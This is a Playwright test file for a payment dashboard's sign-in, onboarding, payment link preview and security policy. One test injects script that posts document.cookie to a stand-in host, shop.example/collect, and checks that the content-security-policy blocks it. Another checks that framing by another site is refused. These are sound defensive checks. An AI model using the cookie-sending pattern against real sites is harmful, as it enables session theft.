import fs from 'fs';
import http from 'http';
import type { AddressInfo } from 'net';
import path from 'path';
import { test, expect, tunnelHeaders } from '../fixtures/test';
import { watchForPolicyViolations } from '../fixtures/fidraq';
import { askForCode, copy, dashboard, emailCode, enterCode, expectHome, newEmail, onboard, signInThroughDashboard, type Lang } from '../fixtures/dashboard';

function reasonText(lang: Lang, reason: string): string {
  const file = path.resolve(__dirname, '../../../internal/i18n/locales', `${lang}.toml`);
  const line = fs.readFileSync(file, 'utf-8').match(new RegExp(`^${reason} = "(.*)"$`, 'm'));
  if (!line) throw new Error(`${reason} is missing from ${lang}.toml`);
  return line[1].split('{')[0].trim();
}

function checkoutText(lang: Lang, key: string): string {
  const file = path.resolve(__dirname, '../../../internal/transport/checkout/pages/locales', `${lang}.toml`);
  const line = fs.readFileSync(file, 'utf-8').match(new RegExp(`^${key} = "(.*)"$`, 'm'));
  if (!line) throw new Error(`${key} is missing from the checkout's ${lang}.toml`);
  return line[1];
}

for (const lang of ['en', 'ar'] as const) {
  test.describe(`in ${lang}`, () => {
    test.use({ locale: lang });

    test('a new merchant signs in with the emailed code and sets up their business', async ({ page }) => {
      await signInThroughDashboard(page, lang, newEmail('abualbaqa.alrundi'));
      await onboard(page, lang, lang === 'ar' ? 'صالح الرندي' : 'Saleh Al-Rundi', lang === 'ar' ? 'قهوة غرناطة' : 'Gharnata Coffee');
      await expectHome(page, lang);
      await expect(page.getByText(lang === 'ar' ? 'قهوة غرناطة' : 'Gharnata Coffee').first()).toBeVisible();
    });

    test('a wrong code is refused and the right one still works', async ({ page }) => {
      const email = newEmail('abualbaqa.alrundi');
      const box = await askForCode(page, lang, email);
      const code = await emailCode(box);
      const wrong = code === '000000' ? '111111' : '000000';
      await enterCode(page, lang, wrong);
      await expect(page.getByText(reasonText(lang, 'SIGN_IN_CODE_WRONG'))).toBeVisible();
      await expect(page.getByLabel(copy(lang)('sign_in_code_label'))).toHaveAttribute('aria-invalid', 'true');
      await enterCode(page, lang, code);
      await expect(page.getByRole('heading', { name: copy(lang)('welcome_title') })).toBeVisible();
    });
  });
}

test('setting up a business survives a lost answer without making a second one', async ({ page }) => {
  await signInThroughDashboard(page, 'en', newEmail('abualbaqa.alrundi'));
  const keys: string[] = [];
  await page.route('**/fidraq.dashboard.workspace.v1.WorkspaceService/CreateOrganization', async (route) => {
    keys.push((route.request().postDataJSON() as { idempotencyKey: string }).idempotencyKey);
    if (keys.length > 1) return route.fallback();
    await route.fetch({ headers: { ...route.request().headers(), ...tunnelHeaders() } });
    await route.abort('connectionreset');
  });
  await page.route('**/fidraq.dashboard.workspace.v1.WorkspaceService/GetWorkspace', async (route) => {
    if (keys.length === 1) return route.abort('connectionreset');
    return route.fallback();
  });
  await onboard(page, 'en', 'Saleh Al-Rundi', 'Gharnata Coffee');
  await expect(page.getByRole('alert')).toBeVisible();
  await page.getByRole('button', { name: copy('en')('welcome_create') }).click();
  await expectHome(page, 'en');
  expect(keys, 'the retry sends the same request key, so the server returns the first business').toHaveLength(2);
  expect(keys[1]).toBe(keys[0]);

  const workspace = await page.evaluate(async () => {
    const res = await fetch('/api/fidraq.dashboard.workspace.v1.WorkspaceService/GetWorkspace', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: '{}' });
    return { status: res.status, body: (await res.json()) as { organizations?: unknown[] } };
  });
  expect(workspace.status, 'the dashboard answers who the user is').toBe(200);
  expect(workspace.body.organizations ?? [], 'the retry reuses the first request and makes no second business').toHaveLength(1);
});

test('the payment link preview shows every box the customer will fill in, as the merchant changes what to ask', async ({ page }) => {
  const violations = await watchForPolicyViolations(page);
  const t = copy('en');
  const [email, phone, card, name] = ['email', 'phone', 'card_information', 'name_on_card'].map((key) => checkoutText('en', key));
  await signInThroughDashboard(page, 'en', newEmail('abualbaqa.alrundi'));
  await onboard(page, 'en', 'Saleh Al-Rundi', 'Gharnata Coffee');
  await expectHome(page, 'en');
  const account = new URL(page.url()).pathname.split('/')[1];

  await page.goto(`${dashboard()}/${account}/test/links/new`);
  const preview = page.frameLocator(`iframe[title="${t('preview_title')}"]`);
  const boxes = preview.locator('[data-payment-element] .label');
  await expect(boxes, 'a new link asks for the email and the name on the card, around the card block').toHaveText([email, card, name]);
  await expect(preview.locator('[data-payment-element] .cells .cell'), 'the card block is the card number, expiry and security code').toHaveCount(3);
  await page.getByLabel(t('link_what')).fill('Najdi dates, 1 kg');
  await expect(preview.getByText('Najdi dates, 1 kg')).toBeVisible();

  for (const [contact, want] of [[t('link_ask_phone'), [phone, card, name]], [t('link_ask_both'), [email, phone, card, name]], [t('link_ask_email'), [email, card, name]]] as const) {
    await page.getByLabel(t('link_ask_contact')).click();
    await page.getByRole('option', { name: contact, exact: true }).click();
    await expect(boxes, `asking for ${contact} shows just that`).toHaveText([...want]);
    await expect(preview.getByText('Najdi dates, 1 kg'), 'what the merchant already typed stays in the preview').toBeVisible();
  }
  await page.getByRole('switch', { name: t('link_ask_name') }).click();
  await expect(boxes, 'without the name, the card block is the last box').toHaveText([email, card]);
  await expect(page.locator('iframe'), 'the preview keeps one frame once it has settled').toHaveCount(1);
  expect(violations, 'the preview breaks neither page\'s policy').toEqual([]);
});

test('signing out in one tab signs out the other', async ({ page, context }) => {
  await signInThroughDashboard(page, 'en', newEmail('abualbaqa.alrundi'));
  await onboard(page, 'en', 'Saleh Al-Rundi', 'Gharnata Coffee');
  await expectHome(page, 'en');
  const other = await context.newPage();
  await other.goto(page.url());
  await expectHome(other, 'en');

  const t = copy('en');
  await page.getByRole('button', { name: /Gharnata Coffee/ }).last().click();
  await page.getByRole('menuitem', { name: t('sign_out') }).click();
  await page.waitForURL('**/sign-in');
  await expect(page.getByRole('heading', { name: t('sign_in_title') })).toBeVisible();

  await other.bringToFront();
  await other.waitForURL('**/sign-in');
  await expect(other.getByRole('heading', { name: t('sign_in_title') }), 'switching back to the other tab shows it signed out').toBeVisible();
  expect(new URL(other.url()).origin).toBe(new URL(dashboard()).origin);
});

test('the dashboard runs only its own scripts, calls only its own API and frames only the checkout preview', async ({ page, baseURL }) => {
  const violations = await watchForPolicyViolations(page);
  const t = copy('en');
  await page.emulateMedia({ colorScheme: 'dark' });

  const first = await page.goto(`${dashboard()}/sign-in`);
  const headers = first!.headers();
  expect(headers['content-security-policy']).toContain("default-src 'none'");
  expect(headers['content-security-policy'], 'the only frame is the payment link preview from the checkout').toContain(`frame-src ${new URL(baseURL!).origin};`);
  expect(headers['x-content-type-options']).toBe('nosniff');
  expect(headers['referrer-policy'], 'account and payment ids in the address never reach another site').toBe('same-origin');
  expect(headers['cross-origin-opener-policy']).toBe('same-origin');
  expect(headers['strict-transport-security']).toBe('max-age=31536000');
  await expect(page.locator('html'), 'the theme script still runs before the first paint').toHaveClass(/dark/);

  await signInThroughDashboard(page, 'en', newEmail('abualbaqa.alrundi'));
  await onboard(page, 'en', 'Saleh Al-Rundi', 'Gharnata Coffee');
  await expectHome(page, 'en');
  const account = new URL(page.url()).pathname.split('/')[1];

  const call = await page.evaluate(async () => {
    const res = await fetch('/api/fidraq.dashboard.workspace.v1.WorkspaceService/GetWorkspace', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: '{}' });
    return { status: res.status, policy: res.headers.get('content-security-policy'), sniff: res.headers.get('x-content-type-options') };
  });
  expect(call, 'an API answer through the dashboard carries the API\'s own headers once, not the page\'s on top').toEqual({ status: 200, policy: "default-src 'none'; frame-ancestors 'none'", sniff: 'nosniff' });

  await page.goto(`${dashboard()}/${account}/test/links/new`);
  await page.getByLabel(t('link_what')).fill('Najdi dates, 1 kg');
  const preview = page.frameLocator(`iframe[title="${t('preview_title')}"]`);
  await expect(preview.getByText('Najdi dates, 1 kg'), 'the checkout preview loads inside the dashboard and follows the form').toBeVisible();

  await page.goto(`${dashboard()}/${account}/nothing-here`);
  await expect(page.getByRole('heading', { name: t('not_found_title') })).toBeVisible();
  await expect(page.getByRole('button', { name: t('not_found_nudge') })).toBeVisible();

  const sent = await page.evaluate(async () => {
    const script = document.createElement('script');
    script.textContent = 'window.ranInline = true';
    document.head.append(script);
    const frame = document.createElement('iframe');
    frame.src = 'https://shop.example/';
    document.body.append(frame);
    return fetch('https://shop.example/collect', { method: 'POST', body: document.cookie }).then(() => 'sent', () => 'refused');
  });
  expect(sent, 'a script that got in cannot send anything to another site').toBe('refused');
  const here = `${new URL(dashboard()).origin}/${account}/nothing-here`;
  await expect
    .poll(() => [...violations].sort(), 'up to here nothing the dashboard does itself broke its policy, and the three things tried above are all it refused')
    .toEqual([`connect-src blocked https://shop.example/collect on ${here}`, `frame-src blocked https://shop.example on ${here}`, `script-src-elem blocked inline on ${here}`]);
  expect(await page.evaluate(() => (window as unknown as { ranInline?: boolean }).ranInline)).toBeUndefined();
  await expect(page.getByRole('heading', { name: t('not_found_title') })).toBeVisible();
});

test('no other site can show the dashboard inside its own page', async ({ page }) => {
  const refusals: string[] = [];
  page.on('console', (m) => {
    if (m.text().includes('frame-ancestors')) refusals.push(m.text());
  });
  const shop = http.createServer((_, res) => res.writeHead(200, { 'Content-Type': 'text/html' }).end(`<!doctype html><iframe src="${dashboard()}/sign-in"></iframe>`));
  await new Promise<void>((listening) => shop.listen(0, '127.0.0.1', listening));
  try {
    await page.goto(`http://127.0.0.1:${(shop.address() as AddressInfo).port}/`);
    await expect.poll(() => refusals.length, { timeout: 30000 }).toBeGreaterThan(0);
    await expect(page.frameLocator('iframe').getByRole('heading', { name: copy('en')('sign_in_title') })).not.toBeAttached();
  } finally {
    shop.close();
  }
});
